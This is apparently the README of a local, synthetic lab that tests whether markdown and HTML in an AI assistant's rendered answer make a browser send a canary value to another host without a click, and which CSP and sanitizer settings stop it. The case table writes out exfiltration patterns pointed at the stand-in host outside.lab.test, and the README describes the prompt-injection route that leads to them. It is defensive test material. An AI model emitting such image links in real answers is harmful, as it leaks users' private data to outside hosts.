# Lab: render-layer exfiltration with a canary

A local, synthetic demo for the Arviser knowledge base article [Zero-click and one-click data theft from AI assistants, 2023 to 2025: six cases and the test they share](https://arviser.com/library/cases/2023-2025-ai-assistant-data-exfiltration). The lab shows when a rendered assistant answer makes the browser send a canary value to another host without a click, and which render-side controls stop it.

There is no model and no real product in this lab. Fixed strings in `cases.mjs` stand in for what a model might write after reading planted text. The lab tests only the layer that turns an answer into HTML, plus the browser's Content Security Policy.

## Safety

- One Node HTTP server, bound to `127.0.0.1`, plays four hosts chosen by the `Host` header: `chat.lab.test` (the chat page), `outside.lab.test` (the listener), `cdn.lab.test` (an allowed host that records any request) and `preview.lab.test` (an allowed host that fetches any URL it gets, server side, restricted to `*.lab.test`).
- Headless Chrome reaches these names through `--host-resolver-rules="MAP *.lab.test 127.0.0.1:<port>, MAP * ~NOTFOUND"`: every `*.lab.test` name goes to 127.0.0.1 (the server answers 421 to names it does not play) and every other name fails to resolve. Resolver rules do not apply to URLs with a literal IP address. No case contains one. Background networking, sync, extensions and component updates are turned off. In the recorded run every request went to a lab host (`hostsSeen` in the result file).
- `.test` is a reserved top-level domain. The canary is `CANARY-<8 random hex>-SYNTHETIC`, new for each run. No real data, credentials or payloads against real services.
- No dependencies, no downloads. The Chrome profile lives in `.tmp-*` inside this folder and is deleted at the end of the run.

## Run

Needs Node 20 or later and Chrome or Chromium.

```
node run.mjs --runs=5 [--chrome=/path/to/chrome]
```

The runner opens every variant and case `--runs` times, reads the listener logs, and writes `results/<UTC start time, to the second>-run.json` (every run, every host seen, CSP reports, the rendered HTML) and a `.md` table next to it. It refuses to overwrite an existing record: it stops before testing if the name is taken, and writes with an exclusive-create flag. `--note=...` stores free text in the record, for example a wrapper command. `--stamp=NAME` replaces the time stamp in the file names, for testing that guard.

A run counts only when Chrome exits 0 and the answer was rendered. Any other run is recorded as `invalid`, never as "no leak", and its cell fails. The runner exits 1 if any cell differs from `expected.json`.

## Variants and cases

| Variant | Renderer | CSP on the chat page |
| --- | --- | --- |
| `naive` | Renders raw HTML, every image and link | none |
| `csp-self` | Same | `img-src 'self'` |
| `csp-broad` | Same | `img-src 'self'` plus `cdn.lab.test` and `preview.lab.test` |
| `strip-inline` | A text filter removes inline images to other hosts, then renders as `naive` | none |
| `fixed` | Decides on parsed tokens: images only from `chat.lab.test` with no query string, raw HTML escaped, links to other hosts shown as text with their host | `default-src 'none'; img-src 'self'; style-src 'unsafe-inline'` |

| Case | What the synthetic answer contains |
| --- | --- |
| `inline-image` | `![..](http://outside.lab.test/...?d=<canary>)` |
| `reference-image` | The same image written as a reference-style link with a separate definition line |
| `link-only` | A plain link with the canary. It needs a click, so page load alone must send nothing |
| `raw-html-img` | An `<img>` tag inside the markdown |
| `allowed-logger` | An image on `cdn.lab.test`, an allowed host that records every request |
| `allowed-preview` | An image on `preview.lab.test`, an allowed host that fetches the URL in its query string |
| `own-image` | Control: our own logo must still load |

Every CSP header also gets `; report-uri /csp-report` appended by the server. "Leak" means a request with the canary reached any host other than `chat.lab.test` during page load. `expected.json` was written before the recorded runs; its sha256 is stored in every result file.

## Result of 2026-11-26, 15:14 UTC

Node v24.12.0, Google Chrome 158.0.8127.36, Linux 7.0.0-43-generic. 5 runs per cell, 175 page loads, 0 invalid runs (all exited 0 and rendered the answer). Every cell matched the expectation. Full record: `results/2026-11-26T151436Z-run.json`. Its file hashes match the code in this folder.

| Case | naive | csp-self | csp-broad | strip-inline | fixed |
| --- | --- | --- | --- | --- | --- |
| inline-image | leak 5/5 | no leak 5/5 | no leak 5/5 | no leak 5/5 | no leak 5/5 |
| reference-image | leak 5/5 | no leak 5/5 | no leak 5/5 | **leak 5/5** | no leak 5/5 |
| link-only | no leak 5/5 | no leak 5/5 | no leak 5/5 | no leak 5/5 | no leak 5/5 |
| raw-html-img | leak 5/5 | no leak 5/5 | no leak 5/5 | **leak 5/5** | no leak 5/5 |
| allowed-logger | leak 5/5 | no leak 5/5 | **leak 5/5** | no leak 5/5 | no leak 5/5 |
| allowed-preview | leak 5/5 | no leak 5/5 | **leak 5/5** | no leak 5/5 | no leak 5/5 |
| own-image | loaded 5/5 | loaded 5/5 | loaded 5/5 | loaded 5/5 | loaded 5/5 |

What it shows:

1. `img-src 'self'` stopped every image case in this browser. In both CSP columns the browser sent one violation report for each blocked image (40 of 40).
2. A CSP that allows a host which records requests, or fetches URLs for you, passes the canary through. The browser did exactly what the policy allowed.
3. A text filter that knows one markdown form misses the reference form and raw HTML.
4. A link alone sent nothing on load. It still sends the canary on a click, which this lab does not simulate.

## Limits

- The renderer is deterministic, so 5 of 5 shows the result is stable, not a rate. With a model in the loop the rate of injected output varies between runs, and a test needs repeats.

- One browser (Chrome 158, headless). Desktop and mobile clients, chat bots, email digests and link unfurlers are not covered. Each needs its own check.

- Plain HTTP. Real pages use HTTPS, where CSP host sources match the same way for these cases.

- Not covered: invisible Unicode tag characters (U+E0000 to U+E007F) in links, `data:` and SVG images, redirects from an allowed host, DNS prefetch and other non-image fetches, and clicks.

- Running the lab inside a Linux network namespace with loopback only (`unshare -rn`) failed: Chrome exited with status 1 in every run. The attempt with this runner is recorded in `results/2026-11-26T151419Z-netns-attempt.json` (35 of 35 runs invalid; the note field names the wrapper, as text the runner was given, not as proof). So the recorded run is not network-isolated by the kernel. It relies on the resolver rules above. The server's `127.0.0.1` bind limits who can reach the server, not where Chrome can connect.

- Earlier runs on 2026-11-26 used two older versions of `run.mjs` that are not in this folder, so their stored hashes cannot be checked here. They are not included in this repository. Their tables match the recorded run.

- `renderer.mjs` is lab code. Use a maintained sanitizer in production and test it with these cases.

## Files

- `renderer.mjs` markdown subset renderer with the four policies
- `cases.mjs` synthetic answers and variants
- `server.mjs` the four lab hosts on `127.0.0.1`
- `run.mjs` the runner and result writer
- `expected.json` expectations, written before the recorded runs
- `LICENSE` MIT, for the code
- `results/` recorded runs

## License

Code: MIT (see `LICENSE`). Result files in `results/` and this README: CC BY 4.0.
